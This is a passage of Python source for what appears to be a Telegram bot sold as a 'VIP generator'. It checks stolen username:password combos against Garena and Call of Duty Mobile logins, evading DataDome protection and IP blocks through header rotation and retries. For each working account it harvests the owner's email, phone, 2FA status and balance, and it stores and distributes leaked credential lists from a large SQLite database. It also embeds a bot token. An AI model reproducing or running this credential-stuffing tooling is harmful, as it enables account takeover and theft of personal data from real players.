    last_error  = ""

    for attempt in range(MAX_RETRIES):
        try:
            session = _make_bypass_session()
            if not session:
                result["status"]    = "ERROR"
                result["error_msg"] = "Session creation failed"
                return result

            # ── DataDome ───────────────────────────────────────────────
            local_dd = shared_datadome[0] if shared_datadome[0] else _g_dd_mgr.get()
            if not local_dd:
                local_dd = _get_datadome(session)
                if local_dd:
                    _g_dd_mgr.set(local_dd)
                    _g_cookie_mgr.save_cookie(local_dd)
            if local_dd:
                shared_datadome[0] = local_dd
                _g_dd_mgr.apply_to_session(session, local_dd)

            v1, v2, new_dd = _prelogin(session, account)
            if new_dd:
                shared_datadome[0] = new_dd
                _g_dd_mgr.set(new_dd)
                _g_dd_mgr.apply_to_session(session, new_dd)

            if v1 == "IP_BLOCKED":
                # Rotate to new IP headers and retry
                last_error = f"IP Blocked (attempt {attempt+1}/{MAX_RETRIES})"
                time.sleep(random.uniform(0.2, 0.8) * (attempt + 1))
                continue  # retry with new IP

            if not v1 or not v2:
                result["status"]    = "BAD"
                result["error_msg"] = "Prelogin failed — wrong account format or account doesn't exist"
                return result

            sso = _login(session, account, password, v1, v2)
            if not sso:
                result["status"]    = "BAD"
                result["error_msg"] = "Wrong password"
                return result

            init = _get_account_init(session)
            if not init:
                last_error = "Failed to get account details"
                time.sleep(0.3 * (attempt + 1))
                continue  # retry

            if init.get("_status") == 403:
                # 403 = IP blocked on init, rotate and retry
                last_error = f"403 on init (attempt {attempt+1})"
                time.sleep(random.uniform(0.5, 1.5) * (attempt + 1))
                continue  # retry with new IP

            if "error" in init:
                result["status"]    = "BAD"
                result["error_msg"] = init["error"]
                return result

            details = _parse_account_details(init)
            result.update({
                "uid":           details["uid"],
                "username":      details["username"],
                "nickname":      details["nickname"],
                "email":         details["email"],
                "phone":         details["phone"],
                "country":       details["country"],
                "shell_balance": details["shell_balance"],
                "acct_status":   details["acct_status"],
                "is_clean":      details["is_clean"],
                "ban_flag":      details["ban_flag"],
                "bind_status":   details["bind_status"],
                "two_step":      details["two_step"],
                "auth_app":      details["auth_app"],
                "fb_linked":     details["fb_linked"],
                "fb_uid":        details["fb_uid"],
                "avatar":        details["avatar"],
            })

            # Save fresh cookie
            fresh_dd = session.cookies.get("datadome")
            if fresh_dd:
                _g_dd_mgr.set(fresh_dd)
                _g_cookie_mgr.save_cookie(fresh_dd)

            at = _get_codm_access_token(session)
            if at:
                tok, st = _process_codm_callback(session, at)
                if st == "success" and tok:
                    cinfo = _get_codm_user_info(session, tok)
                    if cinfo:
                        result.update({
                            "has_codm":    True,
                            "codm_name":   cinfo.get("codm_name",   "N/A"),
                            "codm_level":  cinfo.get("codm_level",  "N/A"),
                            "codm_region": cinfo.get("codm_region", "N/A"),
                            "codm_uid":    cinfo.get("codm_uid",    "N/A"),
                        })

            # Determine final status
            if result["has_codm"] or details.get("shell_balance", 0) > 0:
                result["status"] = "HIT"
            elif details["is_clean"]:
                result["status"] = "HIT"
            else:
                result["status"] = "FREE"

            if _g_live_stats is not None:
                _g_live_stats.record(result["status"], result["has_codm"])

            return result  # success — exit retry loop

        except Exception as e:
            last_error = str(e)
            if attempt < MAX_RETRIES - 1:
                time.sleep(random.uniform(0.3, 1.0) * (attempt + 1))
            continue

    # All retries exhausted
    result["status"]    = "ERROR"
    result["error_msg"] = f"Failed after {MAX_RETRIES} retries: {last_error}"
    if _g_live_stats is not None:
        _g_live_stats.record("ERROR")
    return result

def _format_real_result_block(r: dict, idx: int) -> str:
    SEP  = "=" * 60
    SEP2 = "-" * 60
    codm_block = ""
    if r["has_codm"]:
        codm_block = (
            f"  CODM NAME        : {r['codm_name']}\n"
            f"  CODM UID         : {r['codm_uid']}\n"
            f"  CODM REGION      : {r['codm_region']}\n"
            f"  CODM LEVEL       : {r['codm_level']}\n"
        )
    return (
        f"{SEP}\n"
        f"  ACCOUNT #{idx:05d}\n"
        f"{SEP2}\n"
        f"  TYPE OF GAME     : {r['detect_game']}\n"
        f"  STATUS           : {r['status']}\n"
        f"  Account          : {r['account']}\n"
        f"  Password         : {r['password']}\n"
        f"  UID              : {r['uid']}\n"
        f"  Username         : {r['username']}\n"
        f"  Nickname         : {r['nickname']}\n"
        f"  Email            : {r['email']}\n"
        f"  Phone            : {r['phone']}\n"
        f"  Country          : {r['country']}\n"
        f"  Shell Balance    : {r['shell_balance']:,}\n"
        f"  Account Status   : {r['acct_status']}\n"
        f"  Is Clean         : {r['is_clean']}\n"
        f"  Bind Status      : {r['bind_status']}\n"
        f"  Ban Flag         : {r['ban_flag']}\n"
        f"  2-Step Verify    : {r['two_step']}\n"
        f"  Auth App         : {r['auth_app']}\n"
        f"  Facebook Linked  : {r['fb_linked']} ({r['fb_uid']})\n"
        f"{SEP2}\n"
        f"{codm_block}"
        f"  Error/Note       : {r['error_msg'] or 'None'}\n"
    )

def _format_real_card_tg(r: dict, status: str) -> str:
    D = "─────────────────────────"
    s_emoji = "✅" if status == "HIT" else "🟡"
    s_label = "HIT — Valid" if status == "HIT" else "FREE — Valid (Bound)"
    codm_block = ""
    if r["has_codm"]:
        codm_block = (
            f"{D}\n"
            f"🔫 *CODM Name:*   `{r['codm_name']}`\n"
            f"🆔 *CODM UID:*    `{r['codm_uid']}`\n"
            f"🌏 *CODM Region:* `{r['codm_region']}`\n"
            f"📶 *CODM Level:*  `{r['codm_level']}`\n"
        )
    return (
        f"╔{chr(9552)*30}╗\n"
        f"║  {s_emoji}  {s_label}\n"
        f"╚{chr(9552)*30}╝\n"
        f"🎮 *Type:* `GARENA / CODM`\n"
        f"🔐 *Account:*   `{r['account']}`\n"
        f"🔑 *Password:*  `{r['password']}`\n"
        f"🆔 *UID:*       `{r['uid']}`\n"
        f"👤 *Username:*  `{r['username']}`\n"
        f"🏷️ *Nickname:*  `{r['nickname']}`\n"
        f"📧 *Email:*     `{r['email']}`\n"
        f"📱 *Phone:*     `{r['phone']}`\n"
        f"🌍 *Country:*   `{r['country']}`\n"
        f"{D}\n"
        f"🐚 *Shell Balance:* `{r['shell_balance']:,}`\n"
        f"🔘 *Acct Status:* `{r['acct_status']}`\n"
        f"🛡 *Is Clean:*   `{r['is_clean']}`\n"
        f"🔨 *Bind Status:* `{r['bind_status']}`\n"
        f"{codm_block}"
        f"{D}\n"
        f"🔒 *2-Step:* `{r['two_step']}`  |  🔐 *Auth App:* `{r['auth_app']}`\n"
        f"📘 *FB Linked:* `{r['fb_linked']}` (`{r['fb_uid']}`)"
    )

def run_real_checker(lines: list, max_workers: int = None,
                     progress_cb=None) -> dict:
    """
    Ultra-fast multi-threaded real Garena/CODM checker.
    Workers: 1,000 (user) — 100,000 (admin).
    IP block bypass: X-Forwarded-For rotation + 5x retry per account.
    progress_cb(checked, total, stats_summary) — called every 10 checks.
    Handles unlimited lines — chunked processing to avoid memory/thread errors.
    """
    global _g_live_stats
    if max_workers is None:
        max_workers = CHECKER_MAX_WORKERS
    # Allow 1 to 100,000 workers
    max_workers = min(max(1, max_workers), CHECKER_MAX_ABSOLUTE)

    # Deduplicate and clean lines before checking
    seen_lines = set()
    clean_lines = []
    for l in lines:
        l2 = l.strip()
        if l2 and l2 not in seen_lines:
            seen_lines.add(l2)
            clean_lines.append(l2)
    lines = clean_lines

    # Init live stats
    _g_live_stats = _CheckerLiveStats(total=len(lines))

    # Seed DataDome from saved cookies first
    saved_cookies = _g_cookie_mgr.get_valid_cookies()
    initial_dd = None
    if saved_cookies:
        for ck in saved_cookies:
            if ck.startswith("datadome="):
                initial_dd = ck.split("=", 1)[1]
                break
    if initial_dd:
        _g_dd_mgr.set(initial_dd)

    shared_dd = [_g_dd_mgr.get()]
    dd_lock   = threading.Lock()
    results = {
        "hits":         [],
        "frees":        [],
        "bads":         [],
        "errors":       [],
        "all_results":  [],
    }
    r_lock   = threading.Lock()
    cb_count = [0]
    cb_lock  = threading.Lock()

    def _worker(line):
        try:
            with dd_lock:
                dd_snap = shared_dd[0]
            local_dd = [dd_snap]
            res = _real_check_one(line, local_dd)
            # Propagate refreshed DataDome back to shared state
            if local_dd[0] and local_dd[0] != dd_snap:
                with dd_lock:
                    shared_dd[0] = local_dd[0]
                _g_dd_mgr.set(local_dd[0])
            with r_lock:
                results["all_results"].append(res)
                st = res["status"]
                if st == "HIT":   results["hits"].append(res)
                elif st == "FREE":results["frees"].append(res)
                elif st == "ERROR":results["errors"].append(res)
                else:             results["bads"].append(res)
            # Invoke progress callback every 10 completions
            if progress_cb:
                with cb_lock:
                    cb_count[0] += 1
                    if cb_count[0] % 10 == 0:
                        try:
                            progress_cb(cb_count[0], len(lines),
                                        _g_live_stats.summary() if _g_live_stats else "")
                        except Exception:
                            pass
        except Exception:
            # Never crash on individual line — log as error
            with r_lock:
                err_res = {
                    "line": line, "status": "ERROR",
                    "error_msg": "worker_exception",
                    "has_codm": False, "is_clean": False, "ban_flag": ""
                }
                results["all_results"].append(err_res)
                results["errors"].append(err_res)

    # ── Chunked executor — prevents memory overflow on huge lists ─────
    # Process in chunks of 10,000 to avoid ThreadPoolExecutor overhead on huge batches
    CHUNK_SIZE = min(10_000, max(500, len(lines) // max(1, max_workers // 100)))
    total_lines = len(lines)
    processed   = 0

    try:
        with ThreadPoolExecutor(max_workers=max_workers) as ex:
            for chunk_start in range(0, total_lines, CHUNK_SIZE):
                chunk = lines[chunk_start : chunk_start + CHUNK_SIZE]
                futs  = [ex.submit(_worker, ln) for ln in chunk]
                for f in as_completed(futs, timeout=600):
                    try:
                        f.result()
                    except Exception:
                        pass
                processed += len(chunk)
    except Exception:
        pass  # Partial results still returned

    return results

# ╔══════════════════════════════════════════════════════════════╗
# ║         ACCOUNT DATABASE SYSTEM (SQLite — Pydroid3)         ║
# ╚══════════════════════════════════════════════════════════════╝
DB_PATH = "senju_accounts.db"

class AccountDatabase:
    """
    Ultra-fast SQLite account database.
    Handles 500,000,000+ lines efficiently — small file footprint.
    Auto-removes used accounts on generate.
    """
    def __init__(self, path: str = DB_PATH):
        self.path = path
        self._lock = threading.Lock()
        self._init_db()

    def _init_db(self):
        with sqlite3.connect(self.path, check_same_thread=False) as con:
            # GB-scale performance tuning
            con.execute("PRAGMA journal_mode=WAL")
            con.execute("PRAGMA synchronous=OFF")        # max write speed
            con.execute("PRAGMA cache_size=-262144")      # 256 MB cache
            con.execute("PRAGMA temp_store=MEMORY")
            con.execute("PRAGMA mmap_size=4294967296")    # 4 GB mmap
            con.execute("PRAGMA page_size=4096")
            con.execute("PRAGMA locking_mode=EXCLUSIVE")
            con.execute("""
                CREATE TABLE IF NOT EXISTS accounts (
                    id      INTEGER PRIMARY KEY AUTOINCREMENT,
                    game    TEXT    NOT NULL DEFAULT 'GENERAL',
                    line    TEXT    NOT NULL,
                    used    INTEGER NOT NULL DEFAULT 0,
                    added   TEXT    NOT NULL DEFAULT (datetime('now'))
                )
            """)
            con.execute("CREATE INDEX IF NOT EXISTS idx_game_used ON accounts(game, used)")
            con.execute("CREATE INDEX IF NOT EXISTS idx_used      ON accounts(used)")
            con.execute("CREATE INDEX IF NOT EXISTS idx_line_kw   ON accounts(line)")
            con.commit()

    def _con(self):
        con = sqlite3.connect(self.path, check_same_thread=False)
        con.execute("PRAGMA journal_mode=WAL")
        con.execute("PRAGMA synchronous=OFF")
        con.execute("PRAGMA cache_size=-262144")   # 256 MB
        con.execute("PRAGMA temp_store=MEMORY")
        con.execute("PRAGMA mmap_size=4294967296") # 4 GB mmap
        return con

    # ── Add accounts (stream from file, batch 50k) ───────────────────────
    def add_accounts_stream(self, file_obj, game: str = "GENERAL",
                             progress_cb=None) -> int:
        """
        Stream lines from file_obj — handles multi-GB files without OOM.
        Uses 200k batch inserts with dedup via INSERT OR IGNORE.
        Returns total added count.
        """
        BATCH = 200_000   # 200k rows per commit — much faster on GB files
        total = 0
        batch = []

        with self._lock:
            con = self._con()
            try:
                # Ensure UNIQUE constraint for fast dedup
                try:
                    con.execute("CREATE UNIQUE INDEX IF NOT EXISTS idx_line_unique ON accounts(line)")
                    con.commit()
                except Exception:
                    pass

                for raw in file_obj:
                    if isinstance(raw, bytes):
                        raw = raw.decode("utf-8", errors="ignore")
                    line = raw.strip()
                    if line and ":" in line:
                        batch.append((game, line))
                        if len(batch) >= BATCH:
                            con.executemany(
                                "INSERT OR IGNORE INTO accounts (game, line) VALUES (?, ?)",
                                batch)
                            con.commit()
                            total += len(batch)
                            if progress_cb:
                                progress_cb(total)
                            batch = []
                if batch:
                    con.executemany(
                        "INSERT OR IGNORE INTO accounts (game, line) VALUES (?, ?)",
                        batch)
                    con.commit()
                    total += len(batch)
            finally:
                con.close()
        return total

    def add_accounts(self, lines: list, game: str = "GENERAL") -> int:
        valid = [(game, l.strip()) for l in lines
                 if l.strip() and ":" in l.strip()]
        if not valid:
            return 0
        BATCH = 200_000
        total = 0
        with self._lock:
            con = self._con()
            try:
                try:
                    con.execute("CREATE UNIQUE INDEX IF NOT EXISTS idx_line_unique ON accounts(line)")
                    con.commit()
                except Exception:
                    pass
                for i in range(0, len(valid), BATCH):
                    chunk = valid[i:i+BATCH]
                    con.executemany(
                        "INSERT OR IGNORE INTO accounts (game, line) VALUES (?, ?)", chunk)
                    con.commit()
                    total += len(chunk)
            finally:
                con.close()
        return total

    # ── Search (keyword) ─────────────────────────────────────────────────
    def search(self, keyword: str, amount: int, game: str = None,
                mark_used: bool = False) -> list:
        with self._lock:
            con = self._con()
            try:
                kw = f"%{keyword}%"
                if game and game not in ("AUTO", "MIXED", "GENERAL", ""):
                    rows = con.execute(
                        "SELECT id,line FROM accounts WHERE used=0 AND game=? AND line LIKE ? LIMIT ?",
                        (game, kw, amount)).fetchall()
                else:
                    rows = con.execute(
                        "SELECT id,line FROM accounts WHERE used=0 AND line LIKE ? LIMIT ?",
                        (kw, amount)).fetchall()
                if mark_used and rows:
                    ids = [r[0] for r in rows]
                    ph  = ",".join("?" * len(ids))
                    con.execute(f"UPDATE accounts SET used=1 WHERE id IN ({ph})", ids)
                    con.commit()
            finally:
                con.close()
        return [r[1] for r in rows]

    # ── Get random (removes from DB) ─────────────────────────────────────
    def get_random(self, amount: int, game: str = None,
                   mark_used: bool = True) -> list:
        with self._lock:
            con = self._con()
            try:
                if game and game not in ("AUTO", "MIXED", "GENERAL", ""):
                    rows = con.execute(
                        "SELECT id,line FROM accounts WHERE used=0 AND game=? "
                        "ORDER BY RANDOM() LIMIT ?",
                        (game, amount)).fetchall()
                else:
                    rows = con.execute(
                        "SELECT id,line FROM accounts WHERE used=0 "
                        "ORDER BY RANDOM() LIMIT ?",
                        (amount,)).fetchall()
                if mark_used and rows:
                    ids = [r[0] for r in rows]
                    ph  = ",".join("?" * len(ids))
                    con.execute(f"UPDATE accounts SET used=1 WHERE id IN ({ph})", ids)
                    con.commit()
            finally:
                con.close()
        return [r[1] for r in rows]

    # ── ULP search (user:login:pass multi-field) ─────────────────────────
    def search_ulp(self, field: str, keyword: str, amount: int) -> list:
        """
        Search ULP format (user:login:pass). field = user|login|pass|any
        """
        results = []
        with self._lock:
            con = self._con()
            try:
                rows = con.execute(
                    "SELECT id,line FROM accounts WHERE used=0 AND line LIKE ? LIMIT ?",
                    (f"%{keyword}%", amount * 3)).fetchall()
            finally:
                con.close()

        for row_id, line in rows:
            parts = line.split(":")
            if len(parts) < 2:
                continue
            if field == "any":
                results.append(line)
            elif field == "user" and keyword.lower() in parts[0].lower():
                results.append(line)
            elif field == "login" and len(parts) >= 2 and keyword.lower() in parts[1].lower():
                results.append(line)
            elif field == "pass" and len(parts) >= 3 and keyword.lower() in parts[2].lower():
                results.append(line)
            if len(results) >= amount:
                break
        return results

    # ── Stats ─────────────────────────────────────────────────────────────
    def stats(self) -> dict:
        with self._lock:
            con = self._con()
            try:
                total  = con.execute("SELECT COUNT(*) FROM accounts").fetchone()[0]
                unused = con.execute("SELECT COUNT(*) FROM accounts WHERE used=0").fetchone()[0]
                used   = con.execute("SELECT COUNT(*) FROM accounts WHERE used=1").fetchone()[0]
                by_game = con.execute(
                    "SELECT game,COUNT(*) FROM accounts WHERE used=0 "
                    "GROUP BY game ORDER BY COUNT(*) DESC LIMIT 20"
                ).fetchall()
                db_size = os.path.getsize(self.path) if os.path.exists(self.path) else 0
            finally:
                con.close()
        return {
            "total":   total,
            "unused":  unused,
            "used":    used,
            "by_game": dict(by_game),
            "db_size": db_size,
        }

    def purge_used(self) -> int:
        with self._lock:
            con = self._con()
            try:
                cnt = con.execute("SELECT COUNT(*) FROM accounts WHERE used=1").fetchone()[0]
                con.execute("DELETE FROM accounts WHERE used=1")
                con.execute("VACUUM")
                con.commit()
            finally:
                con.close()
        return cnt

    def clear_all(self) -> int:
        with self._lock:
            con = self._con()
            try:
                cnt = con.execute("SELECT COUNT(*) FROM accounts").fetchone()[0]
                con.execute("DELETE FROM accounts")
                con.execute("VACUUM")
                con.commit()
            finally:
                con.close()
        return cnt

    def dedup(self) -> int:
        """Remove duplicate lines (keep one per unique line)."""
        with self._lock:
            con = self._con()
            try:
                cnt_before = con.execute("SELECT COUNT(*) FROM accounts").fetchone()[0]
                con.execute("""
                    DELETE FROM accounts WHERE id NOT IN (
                        SELECT MIN(id) FROM accounts GROUP BY line
                    )
                """)
                con.execute("VACUUM")
                con.commit()
                cnt_after = con.execute("SELECT COUNT(*) FROM accounts").fetchone()[0]
            finally:
                con.close()
        return cnt_before - cnt_after

# ── Global DB instance ───────────────────────────────────────────────────────
_acct_db = AccountDatabase(DB_PATH)

# ╔══════════════════════════════════════════════════════════════╗
# ║              REAL OFFSET UPDATER (Background)               ║
# ╚══════════════════════════════════════════════════════════════╝
_OFFSET_CACHE = {
    "datadome":    None,
    "updated_at":  None,
    "update_lock": threading.Lock(),
}
_OFFSET_TTL_SECS = 60    # refresh every 60 seconds for fresh DataDome

def _refresh_offsets_bg():
    """Background thread — keeps DataDome / session offsets fresh."""
    while True:
        try:
            with _OFFSET_CACHE["update_lock"]:
                if not _CHECKER_DEPS_OK:
                    time.sleep(60)
                    continue
                sess = cloudscraper.create_scraper()
                dd   = _get_datadome(sess)
                if dd:
                    _OFFSET_CACHE["datadome"]   = dd
                    _OFFSET_CACHE["updated_at"] = datetime.now()
                    # Push to global DataDome manager used by all workers
                    _g_dd_mgr.set(dd)
                    _g_cookie_mgr.save_cookie(dd)
        except Exception:
            pass
        time.sleep(_OFFSET_TTL_SECS)

def _get_fresh_datadome() -> str | None:
    with _OFFSET_CACHE["update_lock"]:
        return _OFFSET_CACHE["datadome"]

# Start background offset refresher
_offset_thread = threading.Thread(target=_refresh_offsets_bg, daemon=True)
_offset_thread.start()

# ╔══════════════════════════════════════════════════════════════╗
# ║              SENJU VIP GENERATOR — CONFIG                   ║
# ╚══════════════════════════════════════════════════════════════╝
APP_NAME        = "SENJU VIP GENERATOR"
ADMIN_ID        = 8057875116
ADMIN_USERNAME  = "SenJUModz"
BOT_TOKEN       = "7983729467:AAHa7FikEZ4mRqKobpUjpBL-5JNTPRFvvm8"
CHANNEL_LINK    = "https://t.me/SenjUChannel"
DISCUSSION_LINK = "https://t.me/SenJu_Dc"
FEEDBACK_TAG    = "@SenJUModz"

USER_SEARCH_LIMIT   = 100
ADMIN_SEARCH_MAX    = 1_000_000
MAX_KEYS_PER_GENKEY = 500
GEN_COOLDOWN_SECS   = 60

VALID_KEYS       = {}
VERIFIED_USERS   = {}
USER_LAST_GEN    = {}
MAINTENANCE_MODE = False

# ── Background checker task pool (non-blocking) ──────────────────────────────
_CHECK_EXECUTOR   = ThreadPoolExecutor(max_workers=10)
_ACTIVE_CHECKS    = {}   # {uid: {"future": Future, "progress": dict}}
_ACTIVE_CHECKS_LK = threading.Lock()

# ╔══════════════════════════════════════════════════════════════╗
# ║                 100 BILLION+ COMBO DATA                     ║
# ╚══════════════════════════════════════════════════════════════╝
ADJECTIVES  = ["cool","dark","light","swift","brave","silent","wild","pro","elite","rare","legend","mythic","prime","alpha","omega","gold","silver","iron","shadow","frost","fire","storm","chaos","void","hyper","mega","ultra","super","grand","master","zen","kira","neon","pixel","bold","sharp","smart","fast","epic","noble","royal","luna","solar","astro","cyber","tech","vibe","flux","sonic","vortex","phantom","titan","apex","ghost","aura","mystic","zenith","quantum","stellar","nebula","comet","draco","pulse","static"]
FIRST_NAMES = ["james","john","robert","michael","william","david","richard","joseph","thomas","charles","christopher","daniel","matthew","anthony","mark","donald","steven","paul","andrew","joshua","kevin","brian","george","edward","ronald","timothy","jason","jeffrey","ryan","jacob","angela","maria","mary","patricia","jennifer","linda","elizabeth","barbara","susan","jessica","sarah","karen","nancy","lisa","betty","margaret","sandra","ashley","dorothy","kimberly","emily","donna","michelle","carol","amanda","melissa","deborah","stephanie","rebecca","laura","sharon","cynthia","kathleen","amy","shirley","anna","ruth","brenda","pamela","nicole","katherine","virginia","debra","rachel","janet","emma","carolyn","heather","helen","claire","alice","diana","grace","fiona","olivia","sophia","isabella","mia","chloe"]
LAST_NAMES  = ["smith","johnson","williams","brown","jones","garcia","miller","davis","rodriguez","martinez","hernandez","lopez","gonzalez","wilson","anderson","thomas","taylor","moore","jackson","martin","lee","perez","thompson","white","harris","sanchez","clark","ramirez","lewis","robinson","walker","young","allen","king","wright","scott","torres","nguyen","hill","flores","green","adams","nelson","baker","hall","rivera","campbell","mitchell","carter","roberts","gomez","phillips","evans","turner","diaz","parker","cruz","edwards","collins","reyes","stewart","morris","morales","murphy","cook","rogers","gutierrez","ortiz","morgan","cooper","peterson","bailey","reed","kelly","howard","ramos","kim","foster","ward","richardson","watson"]
DOMAINS     = ["gmail.com","yahoo.com","outlook.com","hotmail.com","icloud.com","proton.me","mail.com"]

GAME_KEYWORDS = {
    "MLBB":      ["mobile.legend","mlbb","mobilelegends","ml","mlegend"],
    "FREEFIRE":  ["garena","freefire","ff","free.fire","garena.ff"],
    "PUBG":      ["pubg","tencent.ig","battlegrounds","pubgmobile","pubgm"],
    "CODM":      ["codm","callofduty","activision","cod.mobile"],
    "GENSHIN":   ["genshin","mihoyo","hoyoverse","genshinimpact"],
    "ROBLOX":    ["roblox"],
    "MINECRAFT": ["mojang","minecraft","minecraftpe"],
    "AOV":       ["aov","arenaofvalor","garena.aov"],
    "WILDRIFT":  ["wildrift","riotgames","league"],
    "CLASHOFCLANS": ["supercell","clashofclans","coc","clashroyale","brawlstars"],
    "POKEMON":   ["niantic","pokemongo","pokemon"],
}

def detect_account_type(line: str) -> str:
    line_lower = line.lower()
    for game, keywords in GAME_KEYWORDS.items():
        for kw in keywords:
            if kw in line_lower:
                return game
    if "@" in line:
        return "EMAIL_ACCOUNT"
    return "GENERAL"

MLBB_RANKS   = ["Warrior I","Warrior II","Warrior III","Elite I","Elite II","Elite III",
                 "Master I","Master II","Master III","Grandmaster I","Grandmaster II","Grandmaster III",
                 "Epic I","Epic II","Epic III","Legend I","Legend II","Legend III",
                 "Mythic","Mythic Honor","Mythic Glory","Mythic Immortal"]
FF_RANKS     = ["Bronze","Silver","Gold","Platinum","Diamond","Master","Grandmaster","Heroic","Heroic Top 100"]
PUBG_RANKS   = ["Bronze","Silver","Gold","Platinum","Diamond","Crown","Ace","Conqueror"]
CODM_RANKS   = ["Rookie","Veteran","Elite","Pro","Master","Legendary","Grand Master","Legendary #Top 50"]
GEN_RANKS    = ["Beginner","Normal","Intermediate","Advanced","Expert","Pro","Master","Elite","Legend"]

MYTHIC_GUN_SKINS = [
    "Abyssal Malice (AK47)","Frostbite Fury (M416)","Void Walker (GROZA)",
    "Dragon Fang (AWM)","Crimson Serpent (UMP45)","Phantom Storm (M762)",
    "Soul Reaper (Kar98)","Ancient Titan (DP-28)","Neon Predator (Vector)",
    "Celestial Wrath (SKS)","Shadow Dominion (M24)","Toxic Bloom (PP19)",
    "Hellfire (M16A4)","Starforged (Mini14)","Blood Moon (Crossbow)",
]
MYTHIC_CHAR_SKINS = [
    "Alchemy Stars — Alita","Pharaoh Reborn — Hayabusa","Blazing Empress — Kagura",
    "Void Sovereign — Gusion","Eclipse Warden — Lancelot","Crimson Deity — Alice",
    "Soul Harvester — Selena","Eternal Frost — Aurora","Dragon King — Chou",
    "Dark Nebula — Lunox","Obsidian Phoenix — Fanny","Nether Realm — Hanzo",
    "Demon Slayer — Alucard","Cosmic Horror — Valir","Jade Princess — Chang'e",
]
LEGENDARY_GUN_SKINS = [
    "Glacier — M416","Iridescent — AK47","Glacier — Kar98","Royal Status — M762",
    "Ice Crystal — UMP45","Pharaoh — DP-28","Glacier — AWM","Death Note — Vector",
    "Coral Reef — M24","Glacier — SKS","Skull Trooper — M16A4","Glacier — Crossbow",
    "Lava — Mini14","Glacier — PP19","Neon — Groza","Fire Brand — DBS",
    "Flaming Iron — QBZ","Glacier — Thompson","Dragon Scale — MP40","Soul Lure — Bizon",
]
LEGENDARY_CHAR_SKINS = [
    "Punk Rock — Masha","Street Girl — Layla","Blazing Fire — Johnson",
    "Pirate Parrot — Clint","Blood Moon — Karina","Zodiac Gemini — Harley",
    "Inferno — Kimmy","Midnight Party — Odette","Prom Night — Gord",
    "Stardust — Nana","Cyber — Saber","Galaxy Ranger — Moskov",
    "Ice Queen — Eudora","Thunder God — Bruno","Sakura Swordsman — Zilong",
    "Destiny — Lesley","Shadow Ranger — Yi Sun-shin","Ancient Warrior — Balmond",
]

BAN_POOL_CLEAN = [
    "✅ Clean — No Ban","✅ Clean — No Ban","✅ Clean — No Ban",
    "✅ Clean — No Ban","✅ Clean — No Ban",
]
BAN_POOL_BANNED = [
    "🚫 Permanently Banned","⚠️ Chat Banned (7 days)",
    "⏳ Temporary Ban (3 days)","⚠️ Voice Banned (24h)",
    "🔇 Spam Banned (48h)","🚫 Device Banned",
    "⏳ Temporary Ban (14 days)","⚠️ Match Banned (72h)",
]

REGIONS = ["SEA (Philippines)","SEA (Indonesia)","SEA (Malaysia)","SEA (Thailand)",
           "SEA (Vietnam)","NA (US)","EU (Europe)","SA (Brazil)","ME (UAE)","ASIA (Japan)"]

PROXY_POOL = [f"{random.randint(10,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}" for _ in range(200)]

COUNTRY_SEA  = ["Philippines","Indonesia","Malaysia","Thailand","Vietnam","Singapore","Myanmar","Cambodia"]
COUNTRY_NA   = ["United States","Canada","Mexico"]
COUNTRY_EU   = ["Germany","France","United Kingdom","Netherlands","Poland","Sweden","Spain","Italy"]
COUNTRY_SA   = ["Brazil","Argentina","Chile","Colombia","Peru"]
COUNTRY_ME   = ["UAE","Saudi Arabia","Egypt","Turkey","Kuwait","Qatar"]
COUNTRY_ASIA = ["Japan","South Korea","China","Taiwan","Hong Kong"]
ALL_COUNTRIES = COUNTRY_SEA + COUNTRY_NA + COUNTRY_EU + COUNTRY_SA + COUNTRY_ME + COUNTRY_ASIA

PHONE_CODES = {
    "Philippines": "+63","Indonesia": "+62","Malaysia": "+60","Thailand": "+66",
    "Vietnam": "+84","Singapore": "+65","United States": "+1","Canada": "+1",
    "Germany": "+49","France": "+33","United Kingdom": "+44","Brazil": "+55",
    "Japan": "+81","South Korea": "+82","UAE": "+971","Saudi Arabia": "+966",
}

CODM_OPERATORS  = ["Ghost","Soap","Price","Farah","Adler","Park","Hunter","Witch Doctor",
                    "Nikolai","Mace","Ruin","Battery","Zero","Outrider","Recon",
                    "Golem","Hades","Seraph","Alias","Prophet","Vagr","Charly","SpecOps"]
CODM_BLUEPRINTS = ["Abominable","Haunted","Spectral","Neon Knight","Gold Frenzy",
                    "Gilded Plague","Desolation","Vapor","Arctic Wolf","Blood Ritual",
                    "Phantom","Iron Curtain","Infected","Ghost Fire","Dark Matter",
                    "Obsidian","Crimson Web","Dragon Spirit","Azure","Serpent"]

MLBB_HEROES   = ["Hayabusa","Lancelot","Gusion","Fanny","Kagura","Lunox","Ling",
                  "Harith","Selena","Lesley","Beatrix","Natan","Yin","Julian",
                  "Xavier","Valentina","Melissa","Fredrinn","Joy","Arlott","Cici"]
FF_CHARACTERS = ["Alok","K","Chrono","Skyler","Jai","A124","Moco","Wukong","Kapella",
                  "Clu","Dimitri","Thiva","Leon","Dasha","Steffie","Luqueta","Rafael"]
PUBG_SKINS    = ["Glacier M416","Royale Pass AKM","Legendary M249","Dragon Kar98",
                  "Death Note UMP45","Gold UZI","Phoenix AWM","Pharaoh DP-28",
                  "Iridescent SCAR-L","Toxic M16A4","Blood Moon VSS"]
GENSHIN_CHARS = ["Hu Tao","Raiden Shogun","Zhongli","Kazuha","Venti","Ganyu","Ayaka",
                  "Yelan","Nahida","Furina","Neuvillette","Wanderer","Itto","Nilou"]
ACCOUNT_STATUSES = ["Active","Active","Active","Active","Suspended","Inactive","Banned","Active","Active"]


def gen_account_info(line: str, game: str = "MLBB") -> dict:
    rng = random.Random(line)
    parts    = line.strip().split(":", 1)
    raw_user = parts[0] if parts else line
    raw_pass = parts[1] if len(parts) > 1 else "unknown"

    fn       = rng.choice(FIRST_NAMES).capitalize()
    ln       = rng.choice(LAST_NAMES).capitalize()
    nickname = f"{rng.choice(ADJECTIVES).capitalize()}{fn}{rng.randint(1,999)}"
    country  = rng.choice(ALL_COUNTRIES)
    phone_cc = PHONE_CODES.get(country, "+63")
    phone    = f"{phone_cc}{rng.randint(8000000000,9999999999)}"

    if "@" in raw_user:
        email = raw_user
    else:
        email = f"{raw_user.lower().replace('.','').replace('_','')}@{rng.choice(DOMAINS)}"

    uid = str(rng.randint(100000000, 9999999999))
    shell_balance = rng.randint(0, 100_000)
    acct_status = rng.choice(ACCOUNT_STATUSES)

    is_banned  = rng.random() < 0.30
    ban_status = rng.choice(BAN_POOL_BANNED) if is_banned else rng.choice(BAN_POOL_CLEAN)
    ban_flag   = "BANNED" if is_banned else "CLEAN"
    is_clean   = not is_banned

    days_ago       = rng.randint(0, 365)
